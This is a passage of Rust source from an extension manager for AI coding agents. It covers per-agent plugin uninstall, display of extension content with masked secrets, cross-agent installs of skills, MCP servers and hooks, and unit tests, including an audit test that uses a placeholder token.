                            } else if target.is_file() {
                                std::fs::remove_file(target)?;
                            }
                        }
                        deployer::remove_codex_plugin_entry(
                            &adapter.mcp_config_path(),
                            &plugin_key,
                        )?;
                    } else if adapter.name() == "gemini" {
                        if let Some(ref path) = plugin.path {
                            remove_path(path)?;
                        }
                        deployer::remove_gemini_extension_entry(
                            &adapter.base_dir().join("extensions"),
                            &plugin.name,
                        )?;
                    } else if adapter.name() == "copilot" {
                        if let Some(ref path) = plugin.path {
                            remove_path(path)?;
                        }
                        if let (Some(uri), Some(vscode_dir)) =
                            (&plugin.uri, adapter.vscode_user_dir())
                        {
                            // Best-effort: VS Code may hold a lock on state.vscdb
                            if let Err(e) = deployer::remove_vscode_plugin_entry(&vscode_dir, uri) {
                                eprintln!("Warning: failed to clean up VS Code plugin entry: {e}");
                            }
                        }
                    } else if adapter.name() == "hermes" {
                        // Hermes: remove the plugin directory AND drop its name from
                        // config.yaml `plugins.enabled`, so no stale enabled entry is left
                        // behind (a re-install of the same name would otherwise be auto-enabled).
                        // Mirrors how codex/gemini remove both the folder and the config entry.
                        if let Some(ref path) = plugin.path {
                            remove_path(path)?;
                        }
                        deployer::set_hermes_plugin_enabled(
                            &adapter.plugin_config_path(),
                            &plugin.name,
                            false,
                        )?;
                    } else if adapter.name() == "grok" {
                        if let Some(ref path) = plugin.path {
                            remove_path(path)?;
                        }
                        if let Some(id) = plugin.uri.as_deref() {
                            deployer::remove_grok_plugin_lists(
                                &adapter.plugin_config_path(),
                                id,
                                Some(&plugin.name),
                            )?;
                            // Also clean the project lists: upstream merges a
                            // project `[plugins].disabled` ungated, so a stale
                            // entry there would silently disable a future
                            // same-named plugin. (Grok itself never cleans
                            // lists on uninstall; we do better.)
                            if matches!(ext.scope, ConfigScope::Project { .. })
                                && let Some(project_cfg) =
                                    plugin.path.as_ref().and_then(|p| p.parent()).and_then(
                                        crate::adapter::grok::project_config_beside_plugins_dir,
                                    )
                            {
                                deployer::remove_grok_plugin_lists(
                                    &project_cfg,
                                    id,
                                    Some(&plugin.name),
                                )?;
                            }
                        }
                    } else if adapter.name() == "zcode" {
                        deployer::remove_zcode_plugin(
                            &crate::adapter::zcode::plugin_storage_dir(&adapter.base_dir()),
                            &adapter.plugin_config_path(),
                            &plugin_key,
                        )?;
                    } else if let crate::adapter::PluginRemoval::Command { program, args } = removal
                    {
                        // An agent whose plugins are not simply directories
                        // names its own uninstaller, and is never handed to
                        // the file fallback below.
                        run_agent_uninstall(&program, &args)?;
                    } else if let Some(ref path) = plugin.path {
                        remove_path(path)?;
                    }
                }
            }
        }
    }

    // Phase 3: DB delete, only after disk side succeeded. Cascade to any
    // canonical-path siblings — their on-disk files were the same inode
    // (the user reached them through a different agent's symlinked
    // skill_dir) so they're already gone after Phase 2.
    {
        let store = store.lock();
        store.delete_extension(id)?;
        for sib_id in &sibling_ids {
            let _ = store.delete_extension(sib_id);
        }
    }
    Ok(())
}

/// Read the rich on-disk content for an extension (skill text, MCP server
/// config summary, hook detail, plugin README, …). Pure read-only — locks
/// the store only to fetch metadata, then releases before any I/O.
pub fn get_extension_content(
    store: &Mutex<Store>,
    adapters: &[Box<dyn AgentAdapter>],
    id: &str,
) -> Result<ExtensionContent, HkError> {
    let (ext, projects) = {
        let store = store.lock();
        let ext = store
            .get_extension(id)?
            .ok_or_else(|| HkError::NotFound("Extension not found".into()))?;
        let projects = store.list_project_tuples();
        (ext, projects)
    };

    match ext.kind {
        ExtensionKind::Skill => {
            if let Some(loc) = scanner::find_skill_by_id(adapters, id, &ext.agents, &projects) {
                let dir = if loc.entry_path.is_dir() {
                    loc.entry_path.to_string_lossy().to_string()
                } else {
                    loc.skill_file
                        .parent()
                        .map(|p| p.to_string_lossy().to_string())
                        .unwrap_or_default()
                };
                // Detect symlink: check entry itself, then parent skill_dir
                let dir_symlink_target = if loc
                    .skill_dir
                    .symlink_metadata()
                    .map(|m| m.is_symlink())
                    .unwrap_or(false)
                {
                    std::fs::read_link(&loc.skill_dir).ok()
                } else {
                    None
                };
                let symlink_target = if loc
                    .entry_path
                    .symlink_metadata()
                    .map(|m| m.is_symlink())
                    .unwrap_or(false)
                {
                    std::fs::read_link(&loc.entry_path)
                        .ok()
                        .map(|t| t.to_string_lossy().to_string())
                } else if let Some(ref resolved_dir) = dir_symlink_target {
                    let entry_name = loc.entry_path.file_name().unwrap_or_default();
                    Some(resolved_dir.join(entry_name).to_string_lossy().to_string())
                } else {
                    None
                };
                let content = std::fs::read_to_string(&loc.skill_file)?;
                Ok(ExtensionContent {
                    content,
                    path: Some(dir),
                    symlink_target,
                })
            } else {
                Err(HkError::NotFound("Skill file not found".into()))
            }
        }
        ExtensionKind::Mcp => {
            // The trait helper resolves the right file per scope; the
            // scanner's `source_path` is the canonical config path for project
            // entries — we prefer it when set.
            let mut fallback_config_path = ext.source_path.clone();
            for adapter in adapters {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                let Some(config_path) = adapter.mcp_config_path_for(&ext.scope) else {
                    continue;
                };
                if fallback_config_path.is_none() {
                    fallback_config_path = Some(config_path.to_string_lossy().to_string());
                }
                for server in adapter.read_mcp_servers_from(&config_path) {
                    let candidate = scanner::stable_id_with_scope_for(
                        &server.name,
                        "mcp",
                        adapter.name(),
                        &ext.scope,
                    );
                    if candidate == id {
                        // Branch on transport, not url-presence: a Grok table
                        // with both `command` and a url is stdio (command
                        // wins) and must render its command, not the url.
                        let mut lines = if server.transport != crate::adapter::McpTransport::Stdio
                            && let Some(url) = &server.url
                        {
                            let mut lines = vec![
                                format!("Transport: {}", server.transport.as_str()),
                                format!("URL: {}", url),
                            ];
                            if !server.headers.is_empty() {
                                lines.push("Headers:".into());
                                // Real values are masked as `****`; a literal
                                // `<redacted>` shows through so the user can see
                                // which secrets a legacy snapshot lost and must
                                // be re-entered by hand.
                                for (k, v) in &server.headers {
                                    if v == manager::REDACTED_PLACEHOLDER {
                                        lines.push(format!(
                                            "  {} = {}",
                                            k,
                                            manager::REDACTED_PLACEHOLDER
                                        ));
                                    } else {
                                        lines.push(format!("  {} = ****", k));
                                    }
                                }
                            }
                            lines
                        } else {
                            let mut lines = vec![format!("Command: {}", server.command)];
                            if !server.args.is_empty() {
                                lines.push(format!("Args: {}", server.args.join(" ")));
                            }
                            lines
                        };
                        if !server.env.is_empty() {
                            lines.push("Environment:".into());
                            for (k, v) in &server.env {
                                if v == manager::REDACTED_PLACEHOLDER {
                                    lines.push(format!(
                                        "  {} = {}",
                                        k,
                                        manager::REDACTED_PLACEHOLDER
                                    ));
                                } else {
                                    lines.push(format!("  {} = ****", k));
                                }
                            }
                        }
                        return Ok(ExtensionContent {
                            content: lines.join("\n"),
                            path: Some(config_path.to_string_lossy().to_string()),
                            symlink_target: None,
                        });
                    }
                }
            }
            // Disabled MCP: still surface the config path where it lived.
            Ok(ExtensionContent {
                content: ext.description,
                path: fallback_config_path,
                symlink_target: None,
            })
        }
        ExtensionKind::Hook => {
            let mut fallback_config_path = ext.source_path.clone();
            for adapter in adapters {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                let Some(config_path) = adapter.hook_config_path_for(&ext.scope) else {
                    continue;
                };
                if fallback_config_path.is_none() {
                    fallback_config_path = Some(config_path.to_string_lossy().to_string());
                }
                for hook in adapter.read_hooks_from(&config_path) {
                    let hook_name = format!(
                        "{}:{}:{}",
                        hook.event,
                        hook.matcher.as_deref().unwrap_or("*"),
                        hook.command
                    );
                    let candidate = scanner::stable_id_with_scope_for(
                        &hook_name,
                        "hook",
                        adapter.name(),
                        &ext.scope,
                    );
                    if candidate == id {
                        let mut lines = vec![format!("Event: {}", hook.event)];
                        if let Some(m) = &hook.matcher {
                            lines.push(format!("Matcher: {}", m));
                        }
                        lines.push(format!("Command: {}", hook.command));
                        return Ok(ExtensionContent {
                            content: lines.join("\n"),
                            path: Some(config_path.to_string_lossy().to_string()),
                            symlink_target: None,
                        });
                    }
                }
            }
            Ok(ExtensionContent {
                content: ext.description,
                path: fallback_config_path,
                symlink_target: None,
            })
        }
        ExtensionKind::Plugin => {
            for adapter in adapters {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                for plugin in scanner::read_plugins_for_scope(adapter.as_ref(), &ext.scope) {
                    if scanner::plugin_extension_id_for_scope(
                        &plugin.name,
                        &plugin.source,
                        adapter.name(),
                        &ext.scope,
                    ) == id
                    {
                        let path_str = plugin
                            .path
                            .as_ref()
                            .map(|p| p.to_string_lossy().to_string());
                        // Try README.md from plugin dir first, then walk up to
                        // find the repo root (for git-cloned plugins where
                        // README sits one or more levels above the manifest).
                        let content = plugin
                            .path
                            .as_ref()
                            .map(|path| read_plugin_detail(path, &ext.description))
                            .unwrap_or_else(|| ext.description.clone());
                        return Ok(ExtensionContent {
                            content,
                            path: path_str,
                            symlink_target: None,
                        });
                    }
                }
            }
            Ok(ExtensionContent {
                content: ext.description,
                path: None,
                symlink_target: None,
            })
        }
        ExtensionKind::Cli => Ok(ExtensionContent {
            content: ext.description,
            path: None,
            symlink_target: None,
        }),
    }
}

/// The folder a skill is installed into for `adapter` at `scope`: the Hermes
/// category folder when a category is given and the agent has categories,
/// else the scope's skill folder.
pub(crate) fn skill_target_dir(
    adapter: &dyn AgentAdapter,
    scope: &ConfigScope,
    hermes_category: Option<&str>,
) -> Result<std::path::PathBuf, HkError> {
    hermes_category
        .and_then(|category| adapter.skill_dir_for_category(scope, category))
        .or_else(|| adapter.skill_dir_for(scope))
        .ok_or_else(|| {
            HkError::Validation(format!(
                "{} has no skill directory at this scope",
                adapter.name()
            ))
        })
}

/// Something the user should know about an install that went through. The UI
/// words each one in the user's language, by its code.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[serde(tag = "code", rename_all = "snake_case")]
pub enum InstallNotice {
    /// Part of a hook's matcher could not be rewritten in the target agent's
    /// tool names, so the matcher was written as it stood.
    MatcherCopiedAsWritten { matcher: String },
    /// The target agent read MCP servers from `file` only while its own
    /// config listed none, so it no longer loads the ones `file` lists.
    McpFallbackUnread { file: String },
}

/// What `install_to_agent` deployed.
#[derive(Debug, serde::Serialize)]
pub struct AgentInstall {
    /// Skill name, MCP server name, or `event:command` for a hook.
    pub name: String,
    pub notice: Option<InstallNotice>,
}

impl From<String> for AgentInstall {
    fn from(name: String) -> Self {
        Self { name, notice: None }
    }
}

/// Whether the `mcpServers` map in `file` names a server other than
/// `installed`.
fn lists_other_mcp_server(file: &std::path::Path, installed: &str) -> bool {
    std::fs::read_to_string(file)
        .ok()
        .and_then(|content| serde_json::from_str::<serde_json::Value>(&content).ok())
        .and_then(|doc| {
            let servers = doc.get("mcpServers")?.as_object()?;
            Some(servers.keys().any(|name| name != installed))
        })
        .unwrap_or(false)
}

/// A path under the user's home written as `~/…`, the way the docs do.
fn home_relative(path: &std::path::Path) -> String {
    match path.strip_prefix(crate::home_dir()) {
        Ok(rest) => {
            let parts: Vec<_> = rest.iter().map(|part| part.to_string_lossy()).collect();
            format!("~/{}", parts.join("/"))
        }
        Err(_) => path.to_string_lossy().into_owned(),
    }
}

/// Cross-agent deploy: copy a Skill / MCP / Hook / CLI from its source agent
/// into `target_agent` at `target_scope`. The caller rescans afterwards.
pub fn install_to_agent(
    store: &Mutex<Store>,
    adapters: &[Box<dyn AgentAdapter>],
    extension_id: &str,
    target_agent: &str,
    hermes_category: Option<&str>,
    target_scope: &ConfigScope,
) -> Result<AgentInstall, HkError> {
    let (ext, projects) = {
        let store = store.lock();
        let ext = store
            .get_extension(extension_id)?
            .ok_or_else(|| HkError::NotFound("Extension not found".into()))?;
        let projects = store.list_project_tuples();
        (ext, projects)
    };

    // A project-scope deploy must target a project HK already tracks:
    // the scan sync prunes extension rows whose project path is not in
    // the projects table, so an install into an unregistered project would
    // silently vanish on the next rescan. No auto-registration here — the
    // UI only offers registered projects, so this guards direct API calls.
    if let ConfigScope::Project { path, .. } = target_scope
        && !projects.iter().any(|(_, p)| p == path)
    {
        return Err(HkError::Validation(format!(
            "Project '{path}' is not registered in HarnessKit; add the project first"
        )));
    }

    let target_adapter = adapters
        .iter()
        .find(|a| a.name() == target_agent)
        .ok_or_else(|| HkError::NotFound(format!("Agent '{}' not found", target_agent)))?;

    match ext.kind {
        ExtensionKind::Skill => {
            let source_path =
                scanner::find_skill_by_id(adapters, extension_id, &ext.agents, &projects)
                    .map(|loc| loc.entry_path)
                    .ok_or_else(|| HkError::Internal("Could not find source skill files".into()))?;
            let target_dir =
                skill_target_dir(target_adapter.as_ref(), target_scope, hermes_category)?;
            let deployed_name = deployer::deploy_skill(&source_path, &target_dir)?;

            // Propagate install_meta from source to the new target row so
            // cross-agent deploys produce consistent provenance — and let
            // post_install_sync fan that out to cross-vendor siblings (when
            // target_dir is a shared path like `~/.agents/skills/`).
            // Hand-managed sources (no install_meta) skip; the target file
            // is on disk and a future scan_all will pick it up unlinked,
            // matching the source's lack of provenance.
            if let Some(meta) = ext.install_meta.clone() {
                let store_guard = store.lock();
                post_install_sync(
                    &store_guard,
                    adapters,
                    &[target_agent.to_string()],
                    &deployed_name,
                    Some(meta),
                    ext.pack.as_deref(),
                    target_scope,
                )?;
            }
            Ok(deployed_name.into())
        }
        ExtensionKind::Mcp => {
            let mut source_entry = None;
            for adapter in adapters.iter() {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                let Some(source_path) = adapter.mcp_config_path_for(&ext.scope) else {
                    continue;
                };
                for server in adapter.read_mcp_servers_from(&source_path) {
                    let candidate = scanner::stable_id_with_scope_for(
                        &server.name,
                        "mcp",
                        adapter.name(),
                        &ext.scope,
                    );
                    if candidate == extension_id {
                        source_entry = Some(server);
                        break;
                    }
                }
                if source_entry.is_some() {
                    break;
                }
            }
            let mut entry = source_entry.ok_or_else(|| {
                HkError::Internal("Could not find source MCP server config".into())
            })?;
            if target_adapter.needs_path_injection() {
                deployer::ensure_path_injection(&mut entry);
            }
            let config_path = target_adapter
                .mcp_config_path_for(target_scope)
                .ok_or_else(|| {
                    HkError::Validation(match target_scope {
                        ConfigScope::Global => {
                            format!("Installing MCP servers to {target_agent} is not supported")
                        }
                        ConfigScope::Project { .. } => {
                            format!("{target_agent} does not support project-level MCP servers")
                        }
                    })
                })?;
            // The agent reads its fallback file only while its own config
            // lists no server, so the first one written there takes the
            // fallback's servers away from it.
            let unread_fallback =
                target_adapter
                    .mcp_fallback_path_for(target_scope)
                    .filter(|fallback| {
                        target_adapter
                            .read_mcp_servers_from(&config_path)
                            .is_empty()
                            && lists_other_mcp_server(fallback, &entry.name)
                    });
            deployer::deploy_mcp_server(&config_path, &entry, target_adapter.as_ref())?;
            Ok(AgentInstall {
                name: entry.name,
                notice: unread_fallback.map(|fallback| InstallNotice::McpFallbackUnread {
                    file: home_relative(&fallback),
                }),
            })
        }
        ExtensionKind::Hook => {
            let mut source_entry = None;
            for adapter in adapters.iter() {
                if !ext.agents.contains(&adapter.name().to_string()) {
                    continue;
                }
                let config_paths: Vec<std::path::PathBuf> = ext
                    .source_path
                    .as_ref()
                    .map(|p| vec![std::path::PathBuf::from(p)])
                    .unwrap_or_else(|| adapter.hook_config_paths_for(&ext.scope));
                for source_path in config_paths {
                    for hook in adapter.read_hooks_from(&source_path) {
                        let hook_name = format!(
                            "{}:{}:{}",
                            hook.event,
                            hook.matcher.as_deref().unwrap_or("*"),
                            hook.command
                        );
                        let candidate = scanner::stable_id_with_scope_for(
                            &hook_name,
                            "hook",
                            adapter.name(),
                            &ext.scope,
                        );
                        if candidate == extension_id {
                            source_entry = Some((adapter, hook));
                            break;
                        }
                    }
                    if source_entry.is_some() {
                        break;
                    }
                }
            }
            let (source_adapter, mut entry) = source_entry
                .ok_or_else(|| HkError::Internal("Could not find source hook config".into()))?;

            if !target_adapter.supports_hook_kind(entry.kind) {
                return Err(HkError::Validation(format!(
                    "{target_agent} does not support {} hooks",
                    entry.kind.as_str()
                )));
            }

            let notice = if source_adapter.name() == target_adapter.name() {
                // The agent's own hook, bound for another of its scopes: the
                // event and matcher are already in its words.
                None
            } else {
                // Translate event name to the target agent's convention.
                // Agents disagree on hook event names (Claude `PreToolUse` vs
                // Codex `pre_tool_use`, etc.) so a missing translation is a
                // hard error.
                let translated_event = target_adapter
                    .translate_hook_event(&entry.event)
                    .ok_or_else(|| {
                        HkError::Validation(format!(
                            "Hook event '{}' is not supported by {}",
                            entry.event, target_agent
                        ))
                    })?;
                let matcher = entry.matcher.as_deref().map(|matcher| {
                    crate::adapter::hook_tools::translate_matcher(
                        matcher,
                        &entry.event,
                        source_adapter.hook_tool_names(&entry.event),
                        target_adapter.hook_tool_names(&translated_event),
                    )
                });
                let notice =
                    matcher
                        .as_ref()
                        .filter(|translated| !translated.exact)
                        .map(|translated| InstallNotice::MatcherCopiedAsWritten {
                            matcher: translated.matcher.clone(),
                        });
                entry.matcher = matcher.map(|translated| translated.matcher);
                entry.event = translated_event;
                notice
            };

            // Global installs bail out for agents that don't load user-level
            // hooks instead of writing a config that would silently never
            // fire. Project-scope installs are the supported alternative for
            // those agents.
            if matches!(target_scope, ConfigScope::Global)
                && !target_adapter.supports_global_hook_install()
            {
                return Err(HkError::Validation(format!(
                    "{target_agent} does not load user-level (global) hooks yet; \
                     hooks for this agent can only be installed per-project"
                )));
            }
            // Agents without a hook format (OpenClaw) have nowhere to write
            // one; refuse before `deploy_hook` opens — and thereby creates —
            // the config file.
            if target_adapter.hook_format() == crate::adapter::HookFormat::None {
                return Err(HkError::Validation(format!(
                    "{target_agent} does not support hooks"
                )));
            }
            let config_path = target_adapter
                .hook_config_path_for(target_scope)
                .ok_or_else(|| {
                    HkError::Validation(format!(
                        "{target_agent} does not support project-level hooks"
                    ))
                })?;
            deployer::deploy_hook(&config_path, &entry, target_adapter.hook_format())?;

            Ok(AgentInstall {
                name: format!("{}:{}", entry.event, entry.command),
                notice,
            })
        }
        ExtensionKind::Cli => {
            // Deploy the CLI's associated skill to the target agent.
            let binary_name = ext
                .cli_meta
                .as_ref()
                .map(|m| m.binary_name.clone())
                .unwrap_or_else(|| ext.name.to_lowercase());
            // CLI source skills are global-only today, but search every scope
            // so a future project-scoped CLI skill can still seed install_to_agent.
            let locations = scanner::skill_locations(&binary_name, adapters, &projects, None);
            let source_path = locations
                .into_iter()
                .next()
                .map(|(_, path)| path)
                .ok_or_else(|| {
                    HkError::Internal("Could not find source skill files for CLI".into())
                })?;
            let target_dir = target_adapter.skill_dir_for(target_scope).ok_or_else(|| {
                HkError::Validation(format!(
                    "{target_agent} has no skill directory at this scope"
                ))
            })?;
            let deployed_name = deployer::deploy_skill(&source_path, &target_dir)?;
            Ok(deployed_name.into())
        }
        other => Err(HkError::Internal(format!(
            "Cross-agent deploy not supported for '{}' extensions",
            other.as_str()
        ))),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::adapter;
    use crate::error::Refusal;
    use crate::store::Store;
    use std::path::{Path, PathBuf};
    use tempfile::TempDir;

    fn test_store() -> (Store, TempDir) {
        let dir = TempDir::new().unwrap();
        let db_path = dir.path().join("test.db");
        let store = Store::open(&db_path).unwrap();
        (store, dir)
    }

    fn make_skill(scope: ConfigScope, install_meta: Option<InstallMeta>) -> Extension {
        Extension {
            id: "test-id".into(),
            kind: ExtensionKind::Skill,
            name: "test".into(),
            description: String::new(),
            source: Source {
                origin: SourceOrigin::Git,
                url: None,
                version: None,
                commit_hash: None,
                from_manifest: false,
            },
            agents: vec!["claude".into()],
            tags: vec![],
            permissions: vec![],
            enabled: true,
            trust_score: None,
            installed_at: chrono::Utc::now(),
            updated_at: chrono::Utc::now(),
            scope,
            install_meta,
            pack: None,
            source_path: None,
            cli_parent_id: None,
            cli_meta: None,
            mcp_transport: None,
            pinned: false,
        }
    }

    #[test]
    fn a_project_is_registered_once_under_the_path_the_user_knows() {
        let (store, dir) = test_store();
        let root = dir.path().join("demo");
        std::fs::create_dir_all(root.join(".claude")).unwrap();

        let project = add_project(&store, &root.to_string_lossy()).unwrap();
        assert_eq!(project.name, "demo");
        // `std::fs::canonicalize` would give a `\\?\` verbatim path on Windows.
        assert!(!project.path.starts_with(r"\\?\"));

        let same_folder = root.join(".claude").join("..");
        assert!(matches!(
            add_project(&store, &same_folder.to_string_lossy()),
            Err(HkError::Conflict(_))
        ));
    }

    fn meta() -> InstallMeta {
        InstallMeta {
            install_type: "marketplace".into(),
            url: Some("https://github.com/x/y".into()),
            url_resolved: None,
            branch: None,
            subpath: None,
            revision: None,
            remote_revision: None,
            checked_at: None,
            check_error: None,
        }
    }

    #[test]
    fn test_is_update_eligible_global_skill() {
        // Global skill, no install_meta — eligible (auto-link via name match).
        assert!(is_update_eligible(&make_skill(ConfigScope::Global, None)));
        // Global skill, has install_meta — eligible.
        assert!(is_update_eligible(&make_skill(
            ConfigScope::Global,
            Some(meta()),
        )));
    }

    #[test]
    fn test_is_update_eligible_project_skill() {
        let proj = ConfigScope::Project {
            name: "demo".into(),
            path: "/p/demo".into(),
        };
        // Project skill, no install_meta — NOT eligible (user-managed).
        assert!(!is_update_eligible(&make_skill(proj.clone(), None)));
        // Project skill, has install_meta — eligible (HK-installed).
        assert!(is_update_eligible(&make_skill(proj, Some(meta()))));
    }

    #[test]
    fn test_is_update_eligible_non_skill_kinds_skipped() {
        let mut mcp = make_skill(ConfigScope::Global, Some(meta()));
        mcp.kind = ExtensionKind::Mcp;
        assert!(!is_update_eligible(&mcp));
    }

    #[test]
    fn test_audit_dsh_patch_findings_attach_to_first_mcp_row_only() {
        use crate::adapter::dsh::DshAdapter;

        let dir = TempDir::new().unwrap();
        std::fs::create_dir_all(dir.path().join(".dsh")).unwrap();
        // Two dsh MCP servers share ONE patch file with ONE bad `!!js` line
        // (on github) and ONE plaintext secret (on memory).
        std::fs::write(
            dir.path().join(".dsh/cordis.patch.yml"),
            r#"- insert:
    - id: mcp-github
      name: '@deepseek-ai/dsh-mcp-client'
      config:
        serverName: github
        transport: stdio
        command: npx
        env:
          GITHUB_TOKEN: !!js process.env.GITHUB_TOKEN
    - id: mcp-memory
      name: '@deepseek-ai/dsh-mcp-client'
      config:
        serverName: memory
        transport: stdio
        command: npx
        env:
          MEMORY_TOKEN: ghp_abc123def456ghi789jkl012mno345pqr678
"#,
        )
        .unwrap();

        let adapter = DshAdapter::with_home(dir.path().to_path_buf());
        let extensions = crate::scanner::scan_mcp_servers(&adapter);
        assert_eq!(extensions.len(), 2, "both servers should scan");

        let adapters: Vec<Box<dyn AgentAdapter>> =
            vec![Box::new(DshAdapter::with_home(dir.path().to_path_buf()))];
        let results = audit_extensions(&extensions, &adapters);

        // The shared patch file's findings attach to exactly ONE row (the
        // first dsh MCP row) — never duplicated onto every dsh row. The
        // file:line may still point into another server's block; that is the
        // remaining, documented imprecision of reading one shared file.
        let total_rule_findings: usize = results
            .iter()
            .flat_map(|r| &r.findings)
            .filter(|f| f.rule_id == "dsh-js-env-no-fallback")
            .count();
        assert_eq!(total_rule_findings, 1);
        let rows_with_rule = results
            .iter()
            .filter(|r| {
                r.findings
                    .iter()
                    .any(|f| f.rule_id == "dsh-js-env-no-fallback")
            })
            .count();
        assert_eq!(rows_with_rule, 1);

        // The patch text rides `raw_config`, so no OTHER rule sees it: the
        // row that carries the file must not inherit its neighbour's secret.
        let github = results
            .iter()
            .find(|r| r.extension_id == extensions[0].id)
            .expect("first row audited");
        assert!(
            !github
                .findings
                .iter()
                .any(|f| f.rule_id == "plaintext-secrets"),
            "neighbour's token leaked onto the row carrying the shared file: {:?}",
            github.findings
        );
        // …while the row that actually owns the secret still reports it once.
        let secret_reports: usize = results
            .iter()
            .flat_map(|r| &r.findings)
            .filter(|f| f.rule_id == "plaintext-secrets")
            .count();
        assert_eq!(secret_reports, 1);
    }

    #[test]
    fn test_record_skill_revision_stamps_all_siblings() {
        // Regression: after a delegated (skills-CLI) update, the deployed files
        // aren't a git checkout, so a rescan leaves install_revision NULL and the
        // row stays stuck on "update available". record_skill_revision stamps the
        // upstream HEAD across every same-name/same-scope copy so the git-based
        // check sees "up to date".
        let (store, _dir) = test_store();
        let git_meta = |rev: Option<&str>| InstallMeta {
            install_type: "git".into(),
            url: Some("https://github.com/owner/repo.git".into()),
            url_resolved: None,
            branch: None,
            subpath: None,
            revision: rev.map(String::from),
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };
        // Two agent copies of one externally-managed skill, NULL local revision.
        let mut claude = make_skill(ConfigScope::Global, Some(git_meta(None)));
        claude.id = "skill-claude".into();
        claude.name = "my-skill".into();
        claude.source.from_manifest = true;
        claude.source_path = Some("/home/u/.claude/skills/my-skill/SKILL.md".into());
        let mut codex = claude.clone();
        codex.id = "skill-codex".into();
        codex.source_path = Some("/home/u/.codex/skills/my-skill/SKILL.md".into());
        store.insert_extension(&claude).unwrap();
        store.insert_extension(&codex).unwrap();

        let store = Mutex::new(store);
        record_skill_revision(&store, &claude, "abc123def456").unwrap();

        let store = store.lock();
        for id in ["skill-claude", "skill-codex"] {
            let rev = store
                .get_extension(id)
                .unwrap()
                .unwrap()
                .install_meta
                .unwrap()
                .revision;
            assert_eq!(
                rev.as_deref(),
                Some("abc123def456"),
                "{id} should carry the recorded upstream revision"
            );
        }
    }

    #[test]
    fn test_same_scope() {
        let g = ConfigScope::Global;
        let p1 = ConfigScope::Project {
            name: "a".into(),
            path: "/a".into(),
        };
        let p2 = ConfigScope::Project {
            name: "b".into(),
            path: "/b".into(),
        };
        // Project name is irrelevant — same path is the contract.
        let p1_alias = ConfigScope::Project {
            name: "renamed".into(),
            path: "/a".into(),
        };

        assert!(same_scope(&g, &g));
        assert!(same_scope(&p1, &p1_alias));
        assert!(!same_scope(&g, &p1));
        assert!(!same_scope(&p1, &p2));
    }

    /// A Claude home where `demo@mkt` is installed for `scope`, the store,
    /// and the registered project it may belong to.
    fn claude_plugin_home(
        scope: &str,
    ) -> (
        TempDir,
        Mutex<Store>,
        Vec<Box<dyn adapter::AgentAdapter>>,
        PathBuf,
    ) {
        let home = TempDir::new().unwrap();
        let project = home.path().join("proj");
        let cache = home.path().join(".claude/plugins/cache/mkt/demo/1.0.0");
        std::fs::create_dir_all(&cache).unwrap();
        std::fs::create_dir_all(project.join(".claude")).unwrap();
        let store = Store::open(&home.path().join("test.db")).unwrap();
        store.register_project_by_path(&project.to_string_lossy());
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::claude::ClaudeAdapter::with_home(home.path().to_path_buf()),
        )];
        write_claude_registry(home.path(), scope, &project);
        (home, Mutex::new(store), adapters, project)
    }

    fn write_claude_registry(home: &Path, scope: &str, project: &Path) {
        let cache = home.join(".claude/plugins/cache/mkt/demo/1.0.0");
        let registry = serde_json::json!({"plugins": {"demo@mkt": [
            {"scope": scope, "projectPath": project, "installPath": cache}
        ]}});
        std::fs::write(
            home.join(".claude/plugins/installed_plugins.json"),
            registry.to_string(),
        )
        .unwrap();
    }

    fn enable_demo_in(project: &Path) {
        std::fs::write(
            project.join(".claude/settings.json"),
            r#"{"enabledPlugins":{"demo@mkt":true}}"#,
        )
        .unwrap();
    }

    fn rescan(store: &Mutex<Store>, adapters: &[Box<dyn adapter::AgentAdapter>]) -> Vec<Extension> {
        let store = store.lock();
        let projects = store.list_project_tuples();
        store
            .sync_scan(&scanner::scan_all(adapters, &projects))
            .unwrap();
        store
            .list_extensions(Some(ExtensionKind::Plugin), None)
            .unwrap()
    }

    #[test]
    fn rescan_replaces_the_global_row_of_a_project_only_claude_plugin() {
        // Earlier versions stored every Claude plugin as a Global row. What
        // the store held for it belongs to the project's row from now on.
        let (home, store, adapters, project) = claude_plugin_home("user");
        let misplaced = rescan(&store, &adapters).remove(0);
        assert!(matches!(misplaced.scope, ConfigScope::Global));
        let meta = InstallMeta {
            install_type: "marketplace".into(),
            url: Some("mkt/demo".into()),
            url_resolved: None,
            branch: None,
            subpath: None,
            revision: None,
            remote_revision: None,
            checked_at: None,
            check_error: None,
        };
        store.lock().set_install_meta(&misplaced.id, &meta).unwrap();
        write_claude_registry(home.path(), "project", &project);
        enable_demo_in(&project);

        let rows = rescan(&store, &adapters);

        assert_eq!(rows.len(), 1);
        assert!(matches!(rows[0].scope, ConfigScope::Project { .. }));
        assert!(rows[0].enabled);
        assert_eq!(rows[0].install_meta, Some(meta));
    }

    #[test]
    fn deleting_a_claude_project_plugin_uninstalls_it_from_that_project() {
        let (home, store, adapters, project) = claude_plugin_home("project");
        enable_demo_in(&project);
        let row = rescan(&store, &adapters).remove(0);

        delete_extension(&store, &adapters, &row.id).unwrap();

        let read = |path: PathBuf| -> serde_json::Value {
            serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap()
        };
        assert_eq!(
            read(home.path().join(".claude/plugins/installed_plugins.json"))["plugins"],
            serde_json::json!({})
        );
        assert_eq!(
            read(project.join(".claude/settings.json"))["enabledPlugins"],
            serde_json::json!({})
        );
        assert!(rescan(&store, &adapters).is_empty());
    }

    #[test]
    #[cfg(unix)]
    fn canonical_siblings_finds_symlinked_row() {
        // Mirrors the user-visible bug: Antigravity's skill_dir is a symlink
        // pointing into Claude's skill_dir. Deleting Claude's row must
        // cascade to Antigravity's row because the physical file is shared.
        let tmp = TempDir::new().unwrap();
        let claude_dir = tmp.path().join("claude/skills/code-review");
        std::fs::create_dir_all(&claude_dir).unwrap();
        let claude_md = claude_dir.join("SKILL.md");
        std::fs::write(&claude_md, "shared").unwrap();

        let antigravity_parent = tmp.path().join("gemini/antigravity");
        std::fs::create_dir_all(&antigravity_parent).unwrap();
        let antigravity_skills = antigravity_parent.join("skills");
        std::os::unix::fs::symlink(tmp.path().join("claude/skills"), &antigravity_skills).unwrap();
        let antigravity_md = antigravity_skills.join("code-review/SKILL.md");
